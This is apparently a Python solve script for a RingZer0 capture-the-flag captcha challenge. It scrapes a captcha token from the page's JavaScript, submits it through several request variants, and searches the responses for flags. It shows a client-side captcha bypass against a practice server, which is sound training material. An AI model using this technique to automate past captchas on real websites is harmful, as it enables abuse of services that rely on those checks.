#!/usr/bin/env python3
import re
import sys
from http.cookiejar import CookieJar
from pathlib import Path
from urllib.error import HTTPError
from urllib.parse import urlencode, urljoin
from urllib.request import HTTPCookieProcessor, Request, build_opener

BASE = "http://challenges.ringzer0ctf.com:10138/"
FORM = urljoin(BASE, "form1.php")
SUBMIT = urljoin(BASE, "captcha1.php")
OUT = Path(__file__).resolve().parent


def open_raw(opener, url, data=None, headers=None):
    req_headers = {"User-Agent": "captcha-i-variant-probe/1.0"}
    if headers:
        req_headers.update(headers)
    body = None
    if data is not None:
        body = urlencode(data).encode()
        req_headers["Content-Type"] = "application/x-www-form-urlencoded"
    try:
        r = opener.open(Request(url, data=body, headers=req_headers), timeout=15)
        raw = r.read()
        return r.status, r.geturl(), dict(r.headers), raw
    except HTTPError as e:
        return e.code, e.geturl(), dict(e.headers), e.read()


def extract_token(html):
    m = re.search(r'if \(A == "([^"]+)"\)', html)
    if not m:
        raise RuntimeError("no JS captcha token")
    return m.group(1)


def dump(label, status, url, headers, raw):
    (OUT / f"variant_{label}.bin").write_bytes(raw)
    text = raw.decode("utf-8", "replace")
    print(f"\n== {label} ==")
    print(f"status={status} final_url={url} len={len(raw)} repr={raw[:120]!r}")
    print("headers:", headers)
    print("text preview:", text[:500])
    flags = re.findall(r"FLAG-[^<\\s]+", text)
    if flags:
        print("FLAGS:", flags)


def main():
    variants = [
        ("post_captcha", lambda t: (SUBMIT, {"captcha": t}, {"Referer": FORM})),
        ("post_captcha_formid", lambda t: (SUBMIT, {"captcha": t, "captcha-form": t}, {"Referer": FORM})),
        ("post_wrong", lambda t: (SUBMIT, {"captcha": "wrong"}, {"Referer": FORM})),
        ("get_query", lambda t: (SUBMIT + "?" + urlencode({"captcha": t}), None, {"Referer": FORM})),
        ("post_root_action_alt", lambda t: (urljoin(BASE, "captcha/captchabroken.php"), {"captcha": t}, {"Referer": FORM})),
    ]
    for label, build in variants:
        jar = CookieJar()
        opener = build_opener(HTTPCookieProcessor(jar))
        status, url, headers, raw = open_raw(opener, FORM)
        html = raw.decode("utf-8", "replace")
        token = extract_token(html)
        print(f"{label}: fresh token={token} cookies={[(c.name, c.value) for c in jar]}")
        target, data, extra = build(token)
        result = open_raw(opener, target, data=data, headers=extra)
        dump(label, *result)
    return 0


if __name__ == "__main__":
    sys.exit(main())
